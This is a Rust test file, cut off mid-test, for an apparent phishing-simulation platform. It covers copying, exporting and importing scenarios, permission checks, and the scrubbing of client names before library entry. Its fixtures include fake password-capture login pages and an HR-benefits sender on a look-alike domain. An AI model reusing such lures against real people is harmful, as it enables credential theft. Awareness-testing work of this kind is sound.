//! Copies of scenarios between companies, their campaigns and the library.

use std::collections::BTreeSet;

use http::StatusCode;
use serde_json::{Value, json};
use siphon_db::sqlx;
use uuid::Uuid;

mod common;
use common::scripted::eventually;
use common::*;

const PNG: &[u8] = b"\x89PNG\r\n\x1a\n made up";
const ASK: &str = "<form><label>Work from home? <select name=home><option>Yes<option>No</select>\
    </label><img src=img/desk.png><button>Go</button></form>";
const LOGIN: &str =
    "<form><input name=user><input type=password name=pass><button>Go</button></form>";

fn text(v: &Value) -> String {
    v.as_str().unwrap_or_else(|| panic!("no text: {v}")).into()
}

fn scenario_url(v: &Value) -> String {
    format!("/api/v1/scenarios/{}", text(&v["id"]))
}

/// A company whose operator also changes the library.
struct World {
    app: TestApp,
    company: Uuid,
    who: Client,
}

impl World {
    async fn new() -> Self {
        let app = TestApp::new().await;
        let company = app.company("Acme").await;
        let member = app.member_without_mfa(company, &["operator"]).await;
        let w = Self {
            app,
            company,
            who: member.client,
        };
        let id = member.id;
        w.sql(&format!(
            "UPDATE users SET is_library_editor = true WHERE id = '{id}'"
        ))
        .await;
        w
    }

    async fn sql(&self, change: &str) {
        let done = sqlx::raw_sql(change).execute(&self.app.ctx.db.pool).await;
        done.unwrap();
    }

    async fn get(&mut self, url: &str) -> Value {
        let (status, v) = self.who.get(url).await;
        assert_eq!(status, StatusCode::OK, "{url}: {v}");
        v
    }

    async fn make(&mut self, url: &str, body: Value) -> Value {
        let (status, v) = self.who.post(url, body).await;
        assert_eq!(status, StatusCode::CREATED, "{url}: {v}");
        v
    }

    async fn service(&mut self, name: &str, kind: &str) -> Value {
        let url = format!("/api/v1/companies/{}/services", self.company);
        self.make(&url, json!({"name": name, "kind": kind})).await["id"].clone()
    }

    async fn patch(&mut self, url: &str, body: Value) -> Value {
        let (status, v) = self.who.patch(url, body).await;
        assert_eq!(status, StatusCode::OK, "{url}: {v}");
        v
    }

    /// A scenario of the company with everything: an email, a question that leads past the first
    /// sign-in, two pages that ask for passwords, and files.
    async fn scenario(&mut self) -> String {
        let url = format!("/api/v1/companies/{}/scenarios", self.company);
        let made = self.make(&url, json!({"name": "Survey"})).await;
        let url = scenario_url(&made);
        self.patch(
            &url,
            json!({"description": "About working at home", "language": "en", "tags": ["Survey", "HR"]}),
        )
        .await;
        let mut pages = Vec::new();
        for (name, html) in [("Question", ASK), ("First", LOGIN), ("Second", LOGIN)] {
            let body = json!({"name": name, "html": html});
            pages.push(self.make(&format!("{url}/import"), body).await);
        }
        let stage = |n: usize| format!("{url}/stages/{}", text(&pages[n]["id"]));
        let rules = json!([{"field": "home", "test": {"is": "equals", "value": "No"},
                            "then": {"do": "go_to", "stage": pages[2]["id"]}}]);
        self.patch(&stage(0), json!({"version": 1, "rules": rules}))
            .await;
        for (n, name) in [(1, "Acme VPN"), (2, "Acme Berlin")] {
            let service = self.service(name, "vpn").await;
            self.patch(&stage(n), json!({"version": 1, "service": service}))
                .await;
        }
        let body = json!({
            "subject": "Hello", "html": "<a href='{{ link }}'>Go</a><img src=a.png>", "text": "",
        });
        let (status, v) = self.who.put(&format!("{url}/email"), body).await;
        assert!(status.is_success(), "{v}");
        for (of, path) in [
            (stage(0), "img/desk.png"),
            (format!("{url}/email"), "a.png"),
        ] {
            let file = format!("{of}/files?path={path}");
            let (status, v) = self.who.upload(&file, "file", "a", PNG).await;
            assert_eq!(status, StatusCode::CREATED, "{v}");
        }
        url
    }

    /// The body for a copy to the library of what somebody has just looked at.
    async fn looked_at(&mut self, url: &str) -> Value {
        json!({"company": null, "seen": self.get(url).await["updated"]})
    }

    async fn copy(&mut self, url: &str, body: Value) -> String {
        scenario_url(&self.make(&format!("{url}/copy"), body).await)
    }

    /// What a scenario consists of, with the numbers of pages in place of their ids, and all ids.
    async fn content(&mut self, url: &str) -> (Value, BTreeSet<String>) {
        let s = self.get(url).await;
        let mut ids = BTreeSet::from([text(&s["id"])]);
        let stages = s["stages"].as_array().unwrap().clone();
        let places: Vec<String> = stages.iter().map(|p| text(&p["id"])).collect();
        let mut pages = Vec::new();
        for id in &places {
            let page = self.get(&format!("{url}/stages/{id}")).await;
            let files = self.files(&format!("{url}/stages/{id}"), &mut ids).await;
            let mut rules = page["rules"].to_string();
            for (number, id) in places.iter().enumerate() {
                rules = rules.replace(id, &format!("page {number}"));
            }
            let kept = ["name", "slug", "html", "fields"].map(|part| page[part].clone());
            pages.push(json!([kept, rules, files]));
        }
        ids.extend(places);
        let email = self.get(&format!("{url}/email")).await;
        ids.insert(text(&email["id"]));
        let files = self.files(&format!("{url}/email"), &mut ids).await;
        let email = json!([email["subject"], email["html"], email["text"], files]);
        let about = ["description", "language", "tags"].map(|part| s[part].clone());
        (json!([about, email, pages]), ids)
    }

    async fn files(&mut self, of: &str, ids: &mut BTreeSet<String>) -> Vec<Value> {
        let mut files = Vec::new();
        for f in self.get(&format!("{of}/files")).await.as_array().unwrap() {
            ids.insert(text(&f["id"]));
            let bytes = self
                .who
                .download(&format!("{of}/files/{}", text(&f["id"])))
                .await;
            files.push(json!([f["path"], f["content_type"], bytes]));
        }
        files
    }

    async fn services(&mut self, url: &str) -> Vec<(Value, Value)> {
        let s = self.get(url).await;
        let stages = s["stages"].as_array().unwrap().iter();
        stages
            .map(|p| (p["service"].clone(), p["service_kind"].clone()))
            .collect()
    }
}

#[tokio::test]
async fn a_copy_has_everything_under_new_ids() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let engagement = w.app.engagement(w.company).await;
    let campaigns = format!("/api/v1/engagements/{engagement}/campaigns");
    let company = json!({"company": w.company});

    let to_library = w.looked_at(&own).await;
    let entry = w.copy(&own, to_library).await;
    let body = json!({"scenario": entry.rsplit('/').next()});
    let campaign = w.make(&campaigns, body).await;
    let campaign = scenario_url(&campaign["scenario"]);
    let from_campaign = w.looked_at(&campaign).await;
    let all = [
        own.clone(),
        w.copy(&own, company.clone()).await,
        entry.clone(),
        w.copy(&entry, company.clone()).await,
        w.copy(&entry, json!({"company": null})).await,
        campaign.clone(),
        w.copy(&campaign, company).await,
        w.copy(&campaign, from_campaign).await,
    ];
    let (first, _) = w.content(&own).await;
    let mut seen = BTreeSet::new();
    let mut number = 0;
    for url in &all {
        let (content, ids) = w.content(url).await;
        assert_eq!(content, first, "{url}");
        number += ids.len();
        seen.extend(ids);
    }
    assert_eq!(seen.len(), number);
    // The signed authorization of the engagement is a file, too.
    assert_eq!(w.app.stored_file_count().await, 2 * all.len() + 1);

    // Where each of them is.
    let mut places = Vec::new();
    for url in &all {
        let s = w.get(url).await;
        places.push(["company", "library", "campaign"].map(|p| !s[p].is_null()));
    }
    let [company, library, campaign] = [
        [true, false, false],
        [false, true, false],
        [true, false, true],
    ];
    assert_eq!(
        places,
        [
            company, company, library, company, library, campaign, company, library
        ]
    );

    // A change of one is no change of another.
    let s = w.get(&entry).await;
    let page = format!("{entry}/stages/{}", text(&s["stages"][0]["id"]));
    w.patch(&page, json!({"version": 1, "html": format!("{ASK}<p>New")}))
        .await;
    assert_eq!(w.who.delete(&all[1]).await.0, StatusCode::NO_CONTENT);
    assert_eq!(w.content(&all[3]).await.0, first);

    let mut admin = w.app.admin().await;
    let (_, log) = admin
        .get("/api/v1/utils/auditlog?type=scenario.copied")
        .await;
    let entries = log["results"].as_array().unwrap();
    assert_eq!(entries.len(), 6, "{log}");
    let (last, second) = (&entries[0], &entries[3]);
    assert_eq!(last["data"]["library"], true);
    assert_eq!(last["data"]["from"], "Survey");
    assert_eq!(last["data"]["from_company"], "Acme");
    assert_eq!(second["data"]["company"], "Acme");
    assert_eq!(second["data"]["from_library"], true);
}

#[tokio::test]
async fn whoever_copies_says_what_it_is_called() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let company = w.company;
    let body = json!({
        "company": company, "name": "Ankieta", "description": "Po polsku", "language": "pl",
        "tags": ["Kadry"],
    });
    let copy = w.copy(&own, body).await;
    let s = w.get(&copy).await;
    let about = ["name", "description", "language"].map(|n| text(&s[n]));
    assert_eq!(about, ["Ankieta", "Po polsku", "pl"]);
    assert_eq!(s["tags"], json!(["Kadry"]));
    for (body, field) in [
        (json!({"company": company, "name": " "}), "name"),
        (json!({"company": company, "language": "xyz"}), "language"),
        (json!({"company": "Acme"}), "company"),
        (json!({}), "company"),
    ] {
        let (status, v) = w.who.post(&format!("{own}/copy"), body).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{v}");
        assert!(v[field].is_array(), "{v}");
    }
}

#[tokio::test]
async fn services_are_open_in_the_library_and_chosen_again() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let before = w.services(&own).await;
    let to_library = w.looked_at(&own).await;
    let entry = w.copy(&own, to_library).await;
    let open = (Value::Null, json!("vpn"));
    let none = (Value::Null, Value::Null);
    assert_eq!(
        w.services(&entry).await,
        [none.clone(), open.clone(), open.clone()]
    );
    let mut admin = w.app.admin().await;
    assert!(!admin.get(&entry).await.1.to_string().contains("Berlin"));

    // Two pages of the same kind can mean two different services.
    let s = w.get(&entry).await;
    let ids: Vec<String> = (0..3).map(|n| text(&s["stages"][n]["id"])).collect();
    let services = json!({&ids[1]: before[1].0, &ids[2]: before[2].0});
    let body = json!({"company": w.company, "services": services});
    let copy = w.copy(&entry, body).await;
    let chosen: Vec<Value> = w.services(&copy).await.into_iter().map(|s| s.0).collect();
    assert_eq!(
        chosen,
        [Value::Null, before[1].0.clone(), before[2].0.clone()]
    );
    let missing = w.get(&copy).await["missing"].clone();
    assert_eq!(missing, json!([]));

    // One is left for later: then no campaign starts with it.
    let engagement = w.app.engagement(w.company).await;
    let campaigns = format!("/api/v1/engagements/{engagement}/campaigns");
    let entry_id = entry.rsplit('/').next().unwrap();
    let services = json!({&ids[1]: before[1].0, &ids[2]: null});
    let body = json!({"scenario": entry_id, "name": "Spring", "services": services});
    let made = w.make(&campaigns, body).await;
    let copy = scenario_url(&made["scenario"]);
    assert_eq!(w.services(&copy).await[1].0, before[1].0);
    assert_eq!(w.services(&copy).await[2], open);
    let missing = w.get(&copy).await["missing"].clone();
    let page = w.get(&copy).await["stages"][2]["id"].clone();
    assert_eq!(missing.as_array().unwrap().len(), 1, "{missing}");
    assert_eq!(
        (&missing[0]["about"], &missing[0]["stage"]),
        (&json!("service"), &page)
    );
    let url = format!("/api/v1/campaigns/{}", text(&made["id"]));
    let checks = w.get(&url).await["checks"].to_string();
    assert!(checks.contains("Choose the service"), "{checks}");

    // Only services of this company, and only for pages that there are.
    let other = w.app.company("Other").await;
    let mut op = w.app.member(other, &["operator"]).await;
    let body = json!({"name": "Theirs", "kind": "vpn"});
    let (_, theirs) = op
        .post(&format!("/api/v1/companies/{other}/services"), body)
        .await;
    let files = w.app.stored_file_count().await;
    for services in [
        json!({&ids[1]: theirs["id"]}),
        json!({&ids[1]: Uuid::new_v4()}),
        json!({(Uuid::new_v4().to_string()): before[1].0}),
        json!([before[1].0]),
    ] {
        let body = json!({"company": w.company, "services": services});
        let (status, v) = w.who.post(&format!("{entry}/copy"), body).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{v}");
        assert!(v["services"].is_array(), "{v}");
        let body = json!({"scenario": entry_id, "services": services});
        let (status, v) = w.who.post(&campaigns, body).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{v}");
        assert!(v["services"].is_array(), "{v}");
    }
    assert_eq!(w.app.stored_file_count().await, files);
}

#[tokio::test]
async fn a_copy_needs_rights_at_both_ends() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let to_library = w.looked_at(&own).await;
    let entry = w.copy(&own, to_library.clone()).await;
    let acme = w.company;
    let other = w.app.company("Other").await;
    let into = |company: Uuid| json!({"company": company});

    let operator = w.app.member(acme, &["operator"]).await;
    let viewer = w.app.member(acme, &["viewer"]).await;
    let editor = w.app.member_without_mfa(acme, &["viewer"]).await;
    let id = editor.id;
    w.sql(&format!(
        "UPDATE users SET is_library_editor = true WHERE id = '{id}'"
    ))
    .await;
    // An operator of both companies.
    let both = w.app.member_without_mfa(acme, &["operator"]).await;
    let id = both.id;
    w.sql(&format!(
        "INSERT INTO company_members (company_id, user_id, role) VALUES ('{other}', '{id}', 'operator')"
    ))
    .await;
    let files = w.app.stored_file_count().await;
    let mut clients = [operator, viewer, editor.client, both.client];
    let [operator, viewer, editor, both] = [0, 1, 2, 3];
    for (who, url, body, expected) in [
        (operator, &own, to_library.clone(), 403),
        (operator, &entry, into(other), 404),
        (operator, &own, into(other), 404),
        (viewer, &own, into(acme), 403),
        (viewer, &entry, into(acme), 404),
        (editor, &own, to_library.clone(), 403),
        (editor, &entry, into(acme), 403),
        // From one client to another it only goes through the library, where somebody looks at it.
        (both, &own, into(other), 400),
    ] {
        let (status, v) = clients[who].post(&format!("{url}/copy"), body).await;
        assert_eq!(status, expected, "{who} {url} {v}");
    }
    assert_eq!(w.app.stored_file_count().await, files);
    let (status, v) = clients[operator]
        .post(&format!("{entry}/copy"), into(acme))
        .await;
    assert_eq!(status, StatusCode::CREATED, "{v}");
    let (status, v) = clients[both]
        .post(&format!("{entry}/copy"), into(other))
        .await;
    assert_eq!(status, StatusCode::CREATED, "{v}");
    // Nobody puts something of a client there without having looked at it.
    let (status, v) = w
        .who
        .post(&format!("{own}/copy"), json!({"company": null}))
        .await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{v}");
    assert!(v["seen"].is_array(), "{v}");
}

#[tokio::test]
async fn a_copy_is_whole_or_not_there() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let company = json!({"company": w.company});
    // The file of the first page, which comes after that of the email.
    let key: String = sqlx::query_scalar(
        "SELECT storage_key FROM stored_files f JOIN stage_files s ON s.file_id = f.id",
    )
    .fetch_one(&w.app.ctx.db.pool)
    .await
    .unwrap();
    let folder = &w.app.ctx.settings.media_root;
    let find = |dir: std::fs::DirEntry| dir.path().join(&key);
    let direct = folder.join(&key);
    let path = if direct.exists() {
        direct
    } else {
        let folders = std::fs::read_dir(folder).unwrap();
        let mut found = folders.map(|d| find(d.unwrap())).filter(|p| p.exists());
        found.next().unwrap()
    };
    let content = std::fs::read(&path).unwrap();
    std::fs::write(&path, b"damaged").unwrap();
    let to_library = w.looked_at(&own).await;
    for body in [company.clone(), to_library] {
        let (status, v) = w.who.post(&format!("{own}/copy"), body).await;
        assert!(status.is_server_error() || status.is_client_error(), "{v}");
        assert!(text(&v["detail"]).contains("img/desk.png"), "{v}");
        assert_eq!(w.app.stored_file_count().await, 2);
    }
    let count = "SELECT count(*) FROM scenarios";
    let count: i64 = sqlx::query_scalar(count)
        .fetch_one(&w.app.ctx.db.pool)
        .await
        .unwrap();
    assert_eq!(count, 1);
    std::fs::write(&path, content).unwrap();
    w.copy(&own, company).await;
}

impl World {
    /// Lets nobody store files, or not even look at them, until the transaction is over.
    async fn hold(&self, mode: &str) -> sqlx::Transaction<'static, sqlx::Postgres> {
        let mut held = self.app.ctx.db.pool.begin().await.unwrap();
        let sql = format!("LOCK TABLE stored_files IN {mode} MODE");
        sqlx::raw_sql(&sql).execute(&mut *held).await.unwrap();
        held
    }

    /// Until somebody waits for the files.
    async fn somebody_waits(&self) {
        eventually("somebody waits for the files", async || {
            let sql = "SELECT count(*) FROM pg_locks WHERE NOT granted AND database = \
                       (SELECT oid FROM pg_database WHERE datname = current_database())";
            let waiting: i64 = sqlx::query_scalar(sql)
                .fetch_one(&self.app.ctx.db.pool)
                .await
                .unwrap();
            waiting > 0
        })
        .await;
    }
}

#[tokio::test]
async fn whoever_leaves_meanwhile_leaves_nothing_half_done() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let body = w.looked_at(&own).await;
    let file = w.save(&own, "").await;
    let engagement = w.app.engagement(w.company).await;
    let id = own.rsplit('/').next().unwrap().to_string();
    let scenarios = format!("/api/v1/companies/{}/scenarios", w.company);
    let campaigns = format!("/api/v1/engagements/{engagement}/campaigns");
    let files = w.app.stored_file_count().await;
    for (number, what) in ["copy", "library", "import", "campaign"].iter().enumerate() {
        let held = w.hold("SHARE").await;
        let mut who = w.who.clone();
        let sent = async {
            match *what {
                "copy" => {
                    who.post(&format!("{own}/copy"), json!({"company": w.company}))
                        .await
                }
                "library" => who.post(&format!("{own}/copy"), body.clone()).await,
                "import" => {
                    let url = format!("{scenarios}/import");
                    who.upload(&url, "file", "a.zip", &file).await
                }
                _ => who.post(&campaigns, json!({"scenario": id})).await,
            }
        };
        // The browser is closed while the first file is stored.
        tokio::select! {
            answer = sent => panic!("{what}: {answer:?}"),
            () = w.somebody_waits() => {}
        }
        held.rollback().await.unwrap();
        let made = number + 2;
        eventually(&format!("{what} is there"), async || {
            w.scenarios().await == made as i64
        })
        .await;
        assert_eq!(
            w.app.stored_file_count().await,
            files + 2 * (made - 1),
            "{what}"
        );
    }
    let events = "SELECT count(*) FROM audit_log WHERE event IN \
                  ('scenario.copied', 'scenario.imported', 'campaign.created')";
    eventually("all of it is in the audit log", async || {
        let rows = sqlx::query_scalar::<_, i64>(events).fetch_one(&w.app.ctx.db.pool);
        rows.await.unwrap() == 4
    })
    .await;
}

#[tokio::test]
async fn what_changes_meanwhile_is_not_copied_half() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let body = w.looked_at(&own).await;
    let entry = w.copy(&own, body).await;
    let engagement = w.app.engagement(w.company).await;
    let id = entry.rsplit('/').next().unwrap().to_string();
    let campaigns = format!("/api/v1/engagements/{engagement}/campaigns");
    let page = format!(
        "{entry}/stages/{}",
        text(&w.get(&entry).await["stages"][0]["id"])
    );
    let (scenarios, files) = (w.scenarios().await, w.app.stored_file_count().await);
    for what in ["copy", "campaign", "file"] {
        // The texts are read by then, but not all of the files.
        let mode = if what == "file" {
            "ACCESS EXCLUSIVE"
        } else {
            "SHARE"
        };
        let held = w.hold(mode).await;
        let mut who = w.who.clone();
        let sent = async {
            match what {
                "copy" => {
                    who.post(&format!("{entry}/copy"), json!({"company": w.company}))
                        .await
                }
                "campaign" => who.post(&campaigns, json!({"scenario": id})).await,
                _ => who.get(&format!("{entry}/export")).await,
            }
        };
        let change = async {
            w.somebody_waits().await;
            let change = format!(
                "UPDATE stages SET html = html || '<p>{what}' WHERE id = '{}'; \
                 UPDATE scenarios SET updated = clock_timestamp() WHERE id = '{id}'",
                page.rsplit('/').next().unwrap()
            );
            w.sql(&change).await;
            held.rollback().await.unwrap();
        };
        let ((status, v), ()) = tokio::join!(sent, change);
        assert_eq!(status, StatusCode::CONFLICT, "{what}: {v}");
        assert_eq!(
            v["detail"],
            "Somebody changed this scenario just now. Load it again."
        );
        let now = (w.scenarios().await, w.app.stored_file_count().await);
        assert_eq!(now, (scenarios, files), "{what}");
    }
    // Afterwards it has the change.
    let copy = w.copy(&entry, json!({"company": w.company})).await;
    assert_eq!(w.content(&copy).await.0, w.content(&entry).await.0);
}

#[tokio::test]
async fn whoever_sends_and_whoever_approves_names_the_client_too() {
    let mut w = World::new().await;
    w.app.engagement(w.company).await;
    let senders = format!("/api/v1/companies/{}/senders", w.company);
    for (name, host, from) in [
        ("Relay", "smtp.acmebenefits.com", "hr@AcmeBenefits.com"),
        // Without a dot it is a word like any other.
        ("Local", "mail", "staff@mail.example.com"),
    ] {
        let body = json!({"name": name, "host": host, "port": 25, "encryption": "none",
                          "username": "", "from_name": "Benefits", "from_address": from});
        w.make(&senders, body).await;
    }
    let own = w.scenario().await;
    let email = format!("{own}/email");
    let text_of = "The mail from hr@acmebenefits.com. Ask Anna Kowalska, anna@acme.com, the \
                   service desk (+48 22 000 00 00) or it@acmebenefits.com about AcmeBenefits. \
                   Benefits start at smtp.acmebenefits.com. {{ link }}";
    let body = json!({"version": w.get(&email).await["version"], "subject": "Hello",
                      "text": text_of, "html": "<a href='{{ link }}'>Go</a>"});
    let (status, v) = w.who.put(&email, body).await;
    assert_eq!(status, StatusCode::OK, "{v}");
    let shown = w.get(&format!("{own}/mentions")).await;
    let mut found: Vec<Value> = Vec::new();
    for m in shown["mentions"].as_array().unwrap() {
        assert_eq!(m["replaceable"], false, "{m}");
        found.push(json!([m["part"], m["what"], m["count"]]));
    }
    let expected = json!([
        ["text", "+48 22 000 00 00", 1],
        ["text", "Anna Kowalska", 1],
        ["text", "Service desk", 1],
        ["text", "acmebenefits", 1],
        ["text", "acmebenefits.com", 1],
        ["text", "anna@acme.com", 1],
        ["text", "hr@acmebenefits.com", 1],
        ["text", "smtp.acmebenefits.com", 1],
    ]);
    let sorted = |list: &Value| {
        let mut all: Vec<String> = list
            .as_array()
            .unwrap()
            .iter()
            .map(Value::to_string)
            .collect();
        all.sort();
        all
    };
    assert_eq!(sorted(&json!(found)), sorted(&expected));
}

#[tokio::test]
async fn somebody_looks_at_what_names_the_client_first() {
    let mut w = World::new().await;
    w.sql("UPDATE companies SET name = 'Acme Sp. z o.o.', support_address = 'help@acme.com'")
        .await;
    let engagement = w.app.engagement(w.company).await;
    w.sql(&format!(
        "UPDATE engagements SET domains = '{{acme-group.com}}' WHERE id = '{engagement}'"
    ))
    .await;
    let own = w.scenario().await;
    let change =
        json!({"redirect_url": "https://www.acme-group.com/", "tags": ["Acme 2027", "HR"]});
    w.patch(&own, change).await;
    let s = w.get(&own).await;
    let ids: Vec<Value> = (0..3).map(|n| s["stages"][n]["id"].clone()).collect();
    let page = format!("{own}/stages/{}", text(&ids[0]));
    // What stands in such an address is a file, too. The script only looks like one.
    let more =
        "<a href=\"data:text/html;base64,PGI+QWNtZTwvYj4=\">x</a><script>f({data:a,b:1})</script>";
    let html = format!(
        "<title>Acme</title><style>.acme{{}}</style>{more}{ASK}<p>ACME, bob@acme-group.com"
    );
    let rules = json!([{"field": "home", "test": {"is": "equals", "value": "No"},
                        "then": {"do": "ask_again", "message": "Ask Acme"}}]);
    let change = json!({"version": 2, "name": "Acme survey", "html": html, "rules": rules});
    w.patch(&page, change).await;
    for (path, data) in [
        ("img/acme.svg", &b"<svg><text>Acme</text></svg>"[..]),
        ("style.css", b".acme { color: red }"),
        ("a.woff2", b"wOF2"),
    ] {
        let url = format!("{page}/files?path={path}");
        let (status, v) = w.who.upload(&url, "file", "a", data).await;
        assert_eq!(status, StatusCode::CREATED, "{v}");
    }
    let email = format!("{own}/email");
    let body = json!({"version": w.get(&email).await["version"], "subject": "News from Acme",
                      "text": "Hello from Acme Berlin {{ link }}",
                      "html": "<a href='{{ link }}'>Acme</a>"});
    let (status, v) = w.who.put(&email, body).await;
    assert_eq!(status, StatusCode::OK, "{v}");

    let shown = w.get(&format!("{own}/mentions")).await;
    assert_eq!(shown["seen"], w.get(&own).await["updated"]);
    let mut found = Vec::new();
    for m in shown["mentions"].as_array().unwrap() {
        let place = ids.iter().position(|id| *id == m["stage"]);
        found.push(json!([
            place,
            m["part"],
            m["path"],
            m["what"],
            m["count"],
            m["replaceable"]
        ]));
    }
    let expected = json!([
        [null, "tag", null, "Acme", 1, false],
        [null, "end", null, "acme-group.com", 1, false],
        [null, "subject", null, "Acme", 1, true],
        [null, "page", null, "Acme", 1, true],
        [null, "text", null, "Acme", 1, true],
        [null, "text", null, "Acme Berlin", 1, false],
        [0, "name", null, "Acme", 1, false],
        [0, "page", null, "Acme", 2, true],
        [0, "page", null, "acme-group.com", 1, false],
        [0, "style", null, "Acme", 1, false],
        [0, "rule", null, "Acme", 1, false],
        [0, "file", "img/acme.svg", "Acme", 2, false],
        [0, "file", "style.css", "Acme", 1, false],
    ]);
    assert_eq!(json!(found), expected);
    let unread = json!([
        {"stage": null, "path": "a.png", "count": 1},
        {"stage": ids[0], "path": null, "count": 1},
        {"stage": ids[0], "path": "img/acme.svg", "count": 1},
        {"stage": ids[0], "path": "img/desk.png", "count": 1},
    ]);
    assert_eq!(shown["unread"], unread);

    // Somebody changes a page while another one still looks at the list.
    let change = json!({"version": 3, "html": format!("{html}<p>Acme")});
    w.patch(&page, change).await;
    let old = json!({"company": null, "seen": shown["seen"], "replace_name": true});
    let (status, v) = w.who.post(&format!("{own}/copy"), old).await;
    assert_eq!(status, StatusCode::CONFLICT, "{v}");
    let text_of = "This scenario changed meanwhile. Look at the list again.";
    assert_eq!(v["detail"], text_of);
    assert_eq!(w.get("/api/v1/library").await, json!([]));

    // Only the copy is without the name, and where people went at the end stays out.
    let before = w.content(&own).await.0;
    let mut body = w.looked_at(&own).await;
    let plain = w.copy(&own, body.clone()).await;
    assert_eq!(w.content(&plain).await.0, before);
    assert_eq!(w.get(&plain).await["redirect_url"], Value::Null);
    body["replace_name"] = json!(true);
    let copy = w.copy(&own, body).await;
    assert_eq!(w.content(&own).await.0, before);
    let s = w.get(&copy).await;
    let page = w
        .get(&format!("{copy}/stages/{}", text(&s["stages"][0]["id"])))
        .await;
    let new = format!(
        "<title>{{{{ company.name }}}}</title><style>.acme{{}}</style>{more}{ASK}\
         <p>{{{{ company.name }}}}, bob@acme-group.com<p>{{{{ company.name }}}}"
    );
    assert_eq!(page["html"], json!(new));
    let email = w.get(&format!("{copy}/email")).await;
    assert_eq!(email["subject"], "News from {{ company.name }}");
    assert_eq!(email["html"], "<a href='{{ link }}'>{{ company.name }}</a>");
    assert_eq!(
        email["text"],
        "Hello from {{ company.name }} Berlin {{ link }}"
    );

    // An address that says nothing about the client may come along.
    w.patch(&own, json!({"redirect_url": "https://www.example.com/"}))
        .await;
    let body = w.looked_at(&own).await;
    let copy = w.copy(&own, body).await;
    assert_eq!(
        w.get(&copy).await["redirect_url"],
        "https://www.example.com/"
    );
    // An entry of the library belongs to nobody.
    let shown = w.get(&format!("{copy}/mentions")).await;
    assert_eq!(
        (&shown["mentions"], &shown["unread"]),
        (&json!([]), &json!([]))
    );
}

/// Whoever closes the browser in the middle leaves nothing half done.
#[tokio::test]
async fn an_upload_is_finished_when_nobody_waits_for_it() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let page = w.get(&own).await["stages"][0]["id"].clone();
    let files = format!("{own}/stages/{}/files", text(&page));
    let pool = w.app.ctx.db.pool.clone();
    let count =
        async |sql: &str| -> i64 { sqlx::query_scalar(sql).fetch_one(&pool).await.unwrap() };
    let stored = "SELECT count(*) FROM stored_files";
    let before = count(stored).await;

    // The page gets the file only after this, when it is in the storage already.
    let mut lock = pool.begin().await.unwrap();
    let sql = "LOCK TABLE stage_files IN SHARE MODE";
    sqlx::query(sql).execute(&mut *lock).await.unwrap();
    let url = format!("{files}?path=img/new.png");
    tokio::select! {
        done = w.who.upload(&url, "file", "new.png", b"PNG") => panic!("it did not wait: {done:?}"),
        () = eventually("it is stored", async || count(stored).await > before) => {}
    }
    lock.rollback().await.unwrap();
    eventually("the page has it", async || {
        w.get(&files).await.to_string().contains("img/new.png")
    })
    .await;
    assert_eq!(count(stored).await, before + 1);
}

impl World {
    /// Saves a scenario of the company as a file, as somebody who has looked at the list.
    async fn save(&mut self, url: &str, more: &str) -> Vec<u8> {
        let seen = text(&self.get(url).await["updated"]).replace('+', "%2B");
        self.who
            .download(&format!("{url}/export?seen={seen}{more}"))
            .await
    }

    async fn read(&mut self, place: &str, data: &[u8]) -> (StatusCode, Value) {
        let url = format!("/api/v1/{place}/import");
        self.who.upload(&url, "file", "scenario.zip", data).await
    }

    async fn scenarios(&self) -> i64 {
        let count = sqlx::query_scalar("SELECT count(*) FROM scenarios");
        count.fetch_one(&self.app.ctx.db.pool).await.unwrap()
    }
}

#[tokio::test]
async fn a_scenario_goes_into_a_file_and_back() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let company = format!("companies/{}/scenarios", w.company);
    let data = w.save(&own, "").await;
    assert_eq!(w.save(&own, "").await, data);
    let before = w.content(&own).await.0;
    let mut entries = Vec::new();
    for place in ["library", &company] {
        let (status, v) = w.read(place, &data).await;
        assert_eq!(status, StatusCode::CREATED, "{v}");
        assert_eq!(v["name"], "Survey");
        assert_eq!(v["company"].is_null(), place == "library");
        let url = scenario_url(&v);
        assert_eq!(w.content(&url).await.0, before);
        let open = (Value::Null, json!("vpn"));
        assert_eq!(w.services(&url).await[1..], [open.clone(), open]);
        let page = format!("{url}/stages/{}", text(&v["stages"][0]["id"]));
        assert_eq!(w.get(&page).await["report"], Value::Null);
        entries.push(url);
    }
    // One of the library names nobody, so nobody has to look at it.
    let again = w.who.download(&format!("{}/export", entries[0])).await;
    assert_eq!(again, data);

    // Nothing in it says where it comes from.
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&data)).unwrap();
    let mut whole = String::new();
    for number in 0..zip.len() {
        let mut bytes = Vec::new();
        std::io::Read::read_to_end(&mut zip.by_index(number).unwrap(), &mut bytes).unwrap();
        whole += &String::from_utf8_lossy(&bytes);
    }
    for id in w.content(&own).await.1 {
        assert!(!whole.contains(&id));
    }
    let member = w.company.to_string();
    for word in ["Acme", "Berlin", &member] {
        assert!(!whole.contains(word), "{word}");
    }
    let mut admin = w.app.admin().await;
    let (_, log) = admin
        .get("/api/v1/utils/auditlog?type=scenario.exported")
        .await;
    assert_eq!(log["results"].as_array().unwrap().len(), 3, "{log}");
    assert_eq!(log["results"][2]["data"]["company"], "Acme");
    let (_, log) = admin
        .get("/api/v1/utils/auditlog?type=scenario.imported")
        .await;
    assert_eq!(log["results"].as_array().unwrap().len(), 2, "{log}");
}

#[tokio::test]
async fn a_file_leaves_a_company_like_a_copy_for_the_library() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let s = w.get(&own).await;
    let page = format!("{own}/stages/{}", text(&s["stages"][0]["id"]));
    w.patch(&page, json!({"version": 2, "html": format!("{ASK}Acme")}))
        .await;
    w.patch(&own, json!({"redirect_url": "https://acme.example/"}))
        .await;
    let old = text(&s["updated"]).replace('+', "%2B");
    for (query, expected) in [("", 400), (&*format!("?seen={old}"), 409), ("?seen=x", 400)] {
        let (status, v) = w.who.get(&format!("{own}/export{query}")).await;
        assert_eq!(status, expected, "{query} {v}");
    }
